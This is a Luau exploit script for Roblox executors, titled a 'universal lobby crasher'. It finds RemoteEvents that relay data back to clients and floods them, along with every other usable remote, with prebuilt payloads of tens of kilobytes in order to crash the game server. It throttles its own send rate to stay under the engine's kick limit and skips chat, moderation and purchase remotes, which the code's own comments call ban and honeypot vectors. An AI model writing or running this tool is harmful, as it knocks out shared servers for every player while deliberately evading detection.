-- crash.lua — universal lobby crasher | executor-side Luau, GitHub/loadstring edition
-- Vectors: echo-remote relay flood + brute remote-queue sweep. No chat path, no Instances created.
-- Kill: getgenv().crasher_stop = true

local CFG = {
    rate          = 260,     -- total fires/s across every worker (engine throttles FireServer ~500 req/s per client)
    burst         = 48,      -- token bucket depth
    jitter        = 0.012,   -- max random extra wait after each fire (s)
    threads_echo  = 2,       -- workers per echo-confirmed remote
    sweep_min     = 0.08,    -- brute sweep interval bounds (s)
    sweep_max     = 0.22,
    probe_timeout = 1.2,
    max_probe     = 48,
    verbose       = true,
    run_seconds   = math.huge, -- inf = until stopped or the server dies
}

local ST = getgenv().__crshr or {}
getgenv().__crshr = ST
if ST.running then warn("[crash] already running") return end
ST.running, ST.stop = true, false
getgenv().crasher_stop = false

local function stopped()
    return ST.stop == true or getgenv().crasher_stop == true
end

local function log(msg)
    if CFG.verbose then print("[crash] " .. msg) end
end

-- token bucket shared by every worker: keeps total client->server FireServer rate
-- under the engine's own throttle so the kick never lands on us
local Bucket = {}
Bucket.__index = Bucket

local function new_bucket(rate, burst)
    return setmetatable({ rate = rate, burst = burst, tokens = burst, last = os.clock() }, Bucket)
end

function Bucket:take()
    while true do
        local now = os.clock()
        self.tokens = math.min(self.burst, self.tokens + (now - self.last) * self.rate)
        self.last = now
        if self.tokens >= 1 then
            self.tokens -= 1
            return
        end
        task.wait((1 - self.tokens) / self.rate)
    end
end

-- prebuilt payload pool: heavy per call, zero alloc per fire
local POOL = {}
for _, n in ipairs({ 8192, 24576, 49152, 65536 }) do
    POOL[#POOL + 1] = string.rep("A", n)
end
for _, n in ipairs({ 5000, 20000, 30000 }) do
    POOL[#POOL + 1] = table.create(n, "CRSH")
end
-- UnreliableRemoteEvent caps around 900 bytes per event; separate small pool
local POOL_SMALL = {
    string.rep("A", 512),
    string.rep("A", 900),
    table.create(64, "C"),
}
log(("%d payload tiers prebuilt"):format(#POOL))

-- 1 ── scan every remote on this client
local all = {}
pcall(function()
    for _, d in ipairs(game:GetDescendants()) do
        if d:IsA("RemoteEvent") or d:IsA("UnreliableRemoteEvent") then
            all[#all + 1] = d
        end
    end
end)

-- skip every remote whose path smells like chat / moderation / purchases / saved data:
-- those are ban and honeypot vectors, not crash vectors
local DANGER = {
    "chat", "say", "ban", "kick", "report", "moderat", "admin", "blacklist", "whitelist",
    "purchase", "receipt", "robux", "market", "trade", "save", "data", "log", "audit", "vote", "appeal",
}
local function dangerous(r)
    local p = string.lower(r:GetFullName())
    for _, w in ipairs(DANGER) do
        if string.find(p, w, 1, true) then return true end
    end
    return false
end

local remotes = {}
for _, r in ipairs(all) do
    if not dangerous(r) then remotes[#remotes + 1] = r end
end
log(("%d remotes scanned → %d usable"):format(#all, #remotes))

-- 2 ── listener-bearing RemoteEvents = server->client push paths
local suspects = {}
if type(getconnections) == "function" then
    for _, r in ipairs(remotes) do
        if r:IsA("RemoteEvent") then
            local ok, conns = pcall(getconnections, r.OnClientEvent)
            if ok and #conns > 0 then suspects[#suspects + 1] = r end
        end
    end
end
log(("%d listener-bearing remotes"):format(#suspects))

-- 3 ── echo probe: fire a marker; if it bounces back through OnClientEvent the server relays
local echo_remotes = {}
for i, r in ipairs(suspects) do
    if i > CFG.max_probe or stopped() then break end
    local marker = ("CRSH_PRB_%d_%d"):format(math.random(1, 1e9), i)
    local got = false
    local conn = r.OnClientEvent:Connect(function(...)
        for k = 1, select("#", ...) do
            local v = select(k, ...)
            if typeof(v) == "string" and string.find(v, marker, 1, true) then
                got = true
                break
            end
        end
    end)
    pcall(function() r:FireServer(marker) end)
    local t0 = os.clock()
    while os.clock() - t0 < CFG.probe_timeout and not got do task.wait(0.05) end
    conn:Disconnect()
    if got then
        echo_remotes[#echo_remotes + 1] = r
        log("echo confirmed: " .. r:GetFullName())
    end
    task.wait(math.random() * 0.15) -- jittered probe cadence
end

-- 4 ── workers
local bucket = new_bucket(CFG.rate, CFG.burst)

local function fire(r)
    bucket:take()
    local payload
    if r:IsA("UnreliableRemoteEvent") then
        payload = POOL_SMALL[math.random(1, #POOL_SMALL)]
    else
        payload = POOL[math.random(1, #POOL)]
    end
    pcall(function() r:FireServer(payload) end)
    if CFG.jitter > 0 then task.wait(math.random() * CFG.jitter) end
end

-- echo-confirmed relays get dedicated workers: every byte the server accepts is re-sent to every client
for _, r in ipairs(echo_remotes) do
    for _ = 1, CFG.threads_echo do
        task.spawn(function()
            while not stopped() do fire(r) end
        end)
    end
end

-- brute sweep: every usable remote once per jittered interval
if #remotes > 0 then
    task.spawn(function()
        while not stopped() do
            for _, r in ipairs(remotes) do
                if stopped() then break end
                fire(r)
            end
            task.wait(CFG.sweep_min + math.random() * (CFG.sweep_max - CFG.sweep_min))
        end
    end)
end

log(("live — %d echo | %d brute | budget %d/s | kill: getgenv().crasher_stop = true")
    :format(#echo_remotes, #remotes, CFG.rate))

if CFG.run_seconds < math.huge then
    task.spawn(function()
        task.wait(CFG.run_seconds)
        ST.stop = true
    end)
end

task.spawn(function()
    while not stopped() do task.wait(0.25) end
    ST.running = false
    log("stopped")
end)
